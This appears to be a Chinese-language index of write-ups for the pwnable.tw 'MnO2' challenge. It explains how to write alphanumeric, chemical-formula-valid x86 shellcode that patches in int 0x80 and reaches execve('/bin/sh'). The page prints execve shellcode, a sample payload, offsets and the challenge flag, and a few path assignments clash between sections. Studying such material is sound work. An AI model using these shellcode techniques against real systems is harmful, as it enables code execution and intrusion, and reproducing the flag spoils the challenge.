---
tags:
  - alpha-shellcode
  - seccomp-bypass
platform: pwnable.tw
points: 300
arch: i386
libc: static
relro: partial
canary: no
nx: yes
pie: no
references:
  - https://pwnable.tw/challenge/
description: "在 seccomp 限制下，在固定的 RWX 内存区域中执行字母数字 shellcode，利用自修改代码构造系统调用指令。"
proof-of-concept: no
---

# MnO2 — pwnable.tw (300 分)

[← 返回 pwnable.tw 题目索引](README.md)

> `nc chall.pwnable.tw 10301`
>
> Flag: `FLAG{4(7|-||>4|_||\||>|>|_|4|\/|(|\/|b|<(|=35|=|\/||\/|d|\|0|_.-}`

## 题目概览

一个 32 位 Linux 二进制，它用 `scanf("%s")` 把用户输入读入一块固定的 RWX `mmap` 区域，地址为 `0x324F6E4D`（小端 ASCII 的 "MnO2"）。随后验证函数 `check()` 检查输入是否为**合法的化学式** —— 每个字节必须是字母数字，且字符串必须能被切分为元素周期表中真实存在的元素符号序列（一个大写字母、可选的小写字母、可选的数字）。如果检查通过，程序执行 `call eax`，其中 `eax` 指向缓冲区 —— 把输入作为 **shellcode** 执行。

核心挑战：编写**同时又是合法化学式的字母数字 shellcode**。

```bash
checksec:
  Arch:     i386-32-little
  RELRO:    Partial RELRO
  Stack:    No canary found
  NX:       NX enabled (but mmap region is RWX)
  PIE:      No PIE
```

### `call eax` 时的寄存器状态

```text
EAX = 0x324F6E4D  (buffer address, also shellcode entry point)
EBX = 0x00000000
ECX = 0x00000000  (or ptr to element table, varies by libc)
EDX = 0x080489cc  (or similar code pointer)
ESI = libc GOT    (e.g. 0xf7faf000)
EDI = libc GOT    (same as ESI)
```

## 漏洞

### V1 — 在 RWX 页上直接执行 Shellcode（受约束）

**根因：** `main()` 映射了一块固定的 RWX 区域，把用户输入读入其中，验证化学式，然后跳转过去。mmap 的缓冲区没有 W^X 强制保护 —— 只要能通过化学式验证器，你的输入就会作为原生 x86 代码运行。

**约束：** 每个字节都必须是字母数字（`[0-9A-Za-z]`），并且必须能解析为元素周期表中合法元素符号的序列（H, He, Li, Be, B, C, N, O, F, Ne, Na, ..., Lv），后面可跟可选的数字。

这意味着可用的指令集被严重限制在字母数字字节在 x86 中所能编码的范围内：

## 可用的指令集

### 单字节元素（直接的 x86 操作码）

| 元素 | 十六进制 | x86 指令 |
|---------|-----|-----------------|
| `H` | `0x48` | `dec eax` |
| `B` | `0x42` | `inc edx` |
| `C` | `0x43` | `inc ebx` |
| `N` | `0x4E` | `dec esi` |
| `O` | `0x4F` | `dec edi` |
| `F` | `0x46` | `inc esi` |
| `P` | `0x50` | `push eax` |
| `S` | `0x53` | `push ebx` |
| `K` | `0x4B` | `dec ebx` |
| `V` | `0x56` | `push esi` |
| `W` | `0x57` | `push edi` |
| `U` | `0x55` | `push ebp` |
| `Y` | `0x59` | `pop ecx` |
| `I` | `0x49` | `dec ecx` |

### 双字节元素（多字节 gadget）

| 元素 | 字节 | 效果 |
|---------|-------|--------|
| `Xe` | `0x58 0x65` | `pop eax; gs`（前缀） |
| `Na` | `0x4E 0x61` | `dec esi; popad` |
| `Ba` | `0x42 0x61` | `inc edx; popad` |
| `Ca` | `0x43 0x61` | `inc ebx; popad` |
| `Bh` | `0x42 0x68` | `inc edx; push imm32` |
| `Th` | `0x54 0x68` | `push esp; push imm32` |
| `Rh` | `0x52 0x68` | `push edx; push imm32` |
| `Re` | `0x52 0x65` | `push edx; gs`（前缀） |
| `Zr` | `0x5A 0x72` | `pop edx; jb`（短跳转，通常直接落空） |
| `Ar` | `0x41 0x72` | `inc ecx; jb`（短跳转） |
| `Ag` | `0x41 0x67` | `inc ecx; addr16`（前缀） |

### 数字对 Gadget（构成指令的数字后缀）

| 数字 | 字节 | x86 指令 |
|--------|-------|-----------------|
| `10` | `0x31 0x30` | `xor [eax], esi` |
| `11` | `0x31 0x31` | `xor [ecx], esi` |
| `12` | `0x31 0x32` | `xor [edx], esi` |
| `01` | `0x30 0x31` | `xor [ecx], dh` |
| `30` | `0x33 0x30` | `xor esi, [eax]` |
| `32` | `0x33 0x32` | `xor esi, [edx]` |
| `41`–`49` | `0x34 0x3N` | `xor al, imm8` |
| `50000` | `0x35 ...` | `xor eax, imm32` |

## 利用路径

所有解法都必须生成能通过化学式验证器的 shellcode。由于 `int 0x80`（`\xcd\x80`）和 `/bin/sh` 不是字母数字，每种方法都要使用**自修改代码**或**两阶段策略**。这些解法可分为以下几类：

---

### 路径 A — 两阶段：字母数字 `read()` 桩 → 不受约束的 Stage 2（最常见）

**使用者：** 解法 59、378、799、1074、1155、1236、1303、1395、2972、3480、3578、7641、8410、15989、21490、31599 以及 exp.py

**概念：** Stage 1（化学式）是一个自修改解码器，它会：
1. 使用 XOR 操作把 `int 0x80`（`\xcd\x80`）在已知偏移处补丁进自身
2. 为 `read(0, buf, big_count)` 设置寄存器 —— `eax=3, ebx=0, ecx=buf, edx=large`
3. 落过一段 NOP sled（例如 `N` = `dec esi`、`O` = `dec edi`、`B` = `inc edx`）到达已补丁的 `int 0x80`
4. 读入 Stage 2（不受约束的二进制），覆盖缓冲区，然后执行标准的 `execve("/bin/sh")` shellcode

**补丁 `int 0x80` 的关键技巧：**

- **用 ESI/EDI 做 XOR：** 通过 `popad` 或自身 XOR 把 ESI 清零，然后构造目标值。使用 `xor [ecx], esi`（数字 `11`）或 `xor [eax], esi`（数字 `10`）写入任意字节。
- **用 DH 做 XOR：** 使用 `xor [ecx], dh`（数字 `01`）进行字节级写入，在此之前通过 `push`/`pop` 序列加载 DH。
- **用 AL 做 XOR：** 使用 `xor al, imm8`（数字 `4N`）配合 `xor [ecx+offset], al` 来修补内存。
- **占位字节：** 在已知偏移放置 `2O`（= `0x32 0x4F`），然后用正确的值对其做 XOR 以产生 `0xCD 0x80`。

**设置 EAX=3（SYS_read）：**
- `5MnO2` = `xor eax, 0x324F6E4D` → 把 EAX 清零（因为 EAX 本来就持有 `0x324F6E4D`）
- 然后 `xor al, 0x31; xor al, 0x32` → `al = 3`
- 或者：通过 `inc ebx*3; push ebx; pop eax; Xe; dec ebx*3` 压入 3

**设置 EBX=0（fd=stdin）：**
- `popad`（`Na`、`Ba`、`Ca`）从栈弹出 8 个寄存器；预先压入零值即可得到 `ebx=0`
- 或者入口处 EBX 已经是 0

**设置 ECX（缓冲区地址）：**
- `push eax; pop ecx`（`PY`），因为 EAX = 缓冲区地址

**Stage 2：** 标准 NOP sled + `execve("/bin/sh")`：
```nasm
xor eax, eax
push eax
push 0x68732f2f  ; "//sh"
push 0x6e69622f  ; "/bin"
mov ebx, esp
push eax
push ebx
mov ecx, esp
cdq               ; edx = 0
mov al, 0xb
int 0x80
```

**最小化学式示例（解法 1155）：**
```text
PYKSXe4N410AcISXe420AcCCCCSXeKKKBBBBBBAu9
```

---

### 路径 B — 单阶段：通过 XOR 循环就地把整个 `execve` 写进去

**使用者：** 解法 786、2233、8153

**概念：** 不调用 `read()`，而是用 XOR gadget 逐字节把**整个** `execve("/bin/sh")` shellcode 写入内存。这样就不需要第二次 `send()`。

**技巧：** 对 shellcode 的每个字节：
1. 执行 `inc esi`（`F`）所需次数，把 ESI 设为目标字节
2. 用 `xor [ecx], esi`（`11`）写入
3. 用 `dec esi`（`N`）复位，用 `inc ecx`（`Ar`）前进

解法 786 对 shellcode 的每个字节字面上就是执行 `inc esi * ord(c); xor; dec esi * ord(c); xor; inc ecx`。这会产生巨大的 payload，但能在单个阶段内完成。

解法 8153 类似，采用细致的逐字节方法，通过三重 XOR 模式在 ESI/EDI 寄存器中构造 `/bin/sh`，通过内存 XOR 构造 `int 0x80`，然后设置 `popad` 加载全部寄存器并执行系统调用。

**缺点：** payload 可以有数千字节长（上限约为 31337，即题面给出的限制）。

---

### 路径 C — 通过自修改构造 ROP 链 + `ret`

**使用者：** 解法 408、823

**概念：** 不直接执行 shellcode，而是在化学式末尾通过 XOR 构造一条 `ret` 指令（`0xC3`）。同时把一条 ROP 链（或一次 `scanf` 调用）压入栈中。执行到被补丁的 `ret` 时，就会返回进 ROP 链。

**解法 408 的具体做法：**
1. 使用 `popad` 把受控值加载进寄存器
2. 计算 `scanf` 的 PLT 地址，使用 `dec eax` + `xor eax, imm32` 序列
3. 把 `scanf(format="%s", buf=rwx_addr)` 帧压入栈
4. 通过对 payload 末尾做 XOR 写来补丁一条 `ret`（`0xC3 = 0x46 ^ 0x85`）
5. `ret` → `scanf` 读入不受约束的 stage 2 → `execve`

**解法 823 的具体做法：**
1. 使用 GOT 地址（入口时已在 EDI 中）作为基址
2. 在循环中执行 `dec ebx` + `xor [edx], bl`，从 GOT 指针中不断减去值，直到它指向 libc 中的 one-gadget
3. 用 ESI 做 XOR 补丁 `ret`，压入计算出的 one-gadget 地址，然后 `ret` 进去

---

### 路径 D — 伪造 `int 0x80` + 完全在寄存器中构造 `/bin/sh`

**使用者：** 解法 8153（耗时两天的马拉松解法）、2233

**概念：** 永远不调用 `read()` 或 `scanf`。只用符合化学式规则的指令构造整个 `execve("/bin/sh", argv, NULL)` 系统调用：
1. 通过 XOR 链在内存中构造 `/bin/sh\0`（用 ESI/EDI 持有部分值，对压栈常量做 XOR，然后通过 `xor [addr], reg` 写入）
2. 设置 EBX → 指向 `/bin/sh` 的指针，ECX=0, EDX=0, EAX=0xb
3. 用同样的 XOR 技术在已知地址构造 `int 0x80`
4. 落入或跳转到它

这是最难也最繁琐的路径，但只需要一个 payload。

## 利用原语汇总

| 原语 | 技术 | 备注 |
|-----------|-----------|-------|
| 清零 EAX | `5MnO2`（xor eax, 0x324f6e4d） | EAX 本来就是这个值 |
| 清零 ESI/EDI | 配合预先压入零值的 `popad` | 或对内存做 XOR：`30` = `xor esi, [eax]` |
| 清零 EBX | 入口时已是 0，或使用 `popad` | |
| 设置 EAX=3 | XOR 序列：`41` `42` 等 | `xor al, 0x31; xor al, 0x32` = 3 |
| 设置 ECX=buf | `PY`（push eax; pop ecx） | 入口时 EAX = buf |
| 写入任意字节 | XOR：`inc esi*N; xor [ecx],esi; dec esi*N` | 慢但通用 |
| 压入 imm32 | `Bh`、`Th`、`Rh` + 4 个字母数字字节 | 元素前缀 + 4 字节 |
| 补丁 `int 0x80` | XOR `0x324F` 或 `0x3131` → `0xCD80` | 多种 XOR key 组合 |
| NOP sled | `N`（dec esi）、`O`（dec edi）、`B`（inc edx）、`F`（inc esi） | 无害的单字节元素 |
| `popad` | `Na`、`Ba`、`Ca` | 从栈加载 8 个寄存器 |

## 关键偏移

```python
BUF         = 0x324F6E4D   # Fixed mmap'd RWX buffer (= "MnO2" in LE)
mmap_base   = 0x324F6000   # mmap hint address
scanf_plt   = 0x08048420   # (binary-specific)
element_tbl = 0x08048890   # Periodic table strings in .rodata
```

## 解法 write-up

| 文件 | 主要路径 | 关键技术 | 备注 |
|------|-------------|---------------|-------|
| `59.md` | A | XOR 补丁 `int 0x80`（经由 `[ecx+0x73]`）；用 `push/pop` 设置 eax=3 | 为每种化合物都标注了 ASM |
| `378.md` | A | 紧凑的化学式；用 XOR 构造 `int 0x80` | 短 payload |
| `408.md` | C | 为 `scanf()` 构造 ROP；通过 XOR 补丁 `ret` | 优雅的栈迁移思路 |
| `751.md` | B | Perl 单行脚本；`dec eax` + `xor [eax],esi` 字节写入器 | 纯 Bash，不用 Python |
| `755.md` | D | 大量 XOR 链，就地构造 `/bin/sh` 和 `int 0x80` | 2048+ 字节的单阶段 |
| `786.md` | B | 对 execve 的每个字节执行 `inc esi*N; xor; dec esi*N` | 逐字节爆破 |
| `799.md` | A | `popad` 清零 + `xor` 补丁；干净精简 | |
| `823.md` | C | 基于 GOT 相对偏移的 one_gadget；喷射 `dec ebx` + XOR 循环 | 依赖 libc |
| `1074.md` | A | 自修改；补丁 `int 0x80` 和 `/bin/sh` | 紧凑 |
| `1155.md` | A | 极简：XOR [eax+0x65] 补丁；43 字节内 `call read` | 已知最短的化学式 |
| `1236.md` | A | `popad` + 通过 `Rh` 压栈做 XOR | 干净的寄存器设置 |
| `1303.md` | A | `Rh` 压栈 + `xor [eax],dh` 补丁 | |
| `1395.md` | A | 用 `5MnO2` 清零 EAX；用 `popad` 设置寄存器 | 极简且干净 |
| `2121.md` | A | 用 ecx 对 `[eax+0x65]` 做 XOR；用 push/pop 设置 eax=3 | |
| `2233.md` | A | `xor dword ptr [eax+0x50],edx` + xor 链 | 使用 `[eax+imm]` 寻址 |
| `2972.md` | A | `inc ecx`（经由 `At0`）；`xor [esi+0x34], ecx` 字节写入器 | 冗长但有条理 |
| `3480.md` | A | 紧凑：`5MnO2` 清零 + `Ag` inc_ecx | |
| `3578.md` | A | `xor [ecx+ebp*2+offset]` 索引写入 | 使用 EBP 作为索引 |
| `6247.md` | A | `pop edx`（经由 `Zr`）；`push val`（经由 `Bh`） | |
| `7641.md` | A | `xor [eax+0x65], al` + `Hf` 前缀写入 | |
| `8153.md` | D | 完整单阶段：在 ESI/EDI 中构造 `/bin/sh`，伪造 `int 0x80` | 耗时两天；370+ 行 |
| `8410.md` | A | `xor [eax+0x65],ecx` 配合 `Th` 压栈 | |
| `15989.md` | A | `Si2` xor gadget；用 `O` NOP 作为 padding | |
| `21490.md` | A | `xor esi,[eax]` 然后 `xor [ecx],esi` 链 | 完整的 ASM gadget 表 |
| `31599.md` | A | `1He` xor + `Ag` inc_ecx + `ThK111` 压栈 | 紧凑，运用 XOR 技巧 |

## 文件

| 文件 | 说明 |
|------|-------------|
| `exp.py` | 可用的两阶段 exploit（化学式 → `read()` → `execve`） |
| `desc.txt` | 题目描述 |
| `artifacts/mno2` | 原始题目二进制（i386，stripped） |
| `solution/*.md` | 社区 write-up（72 篇解法） |
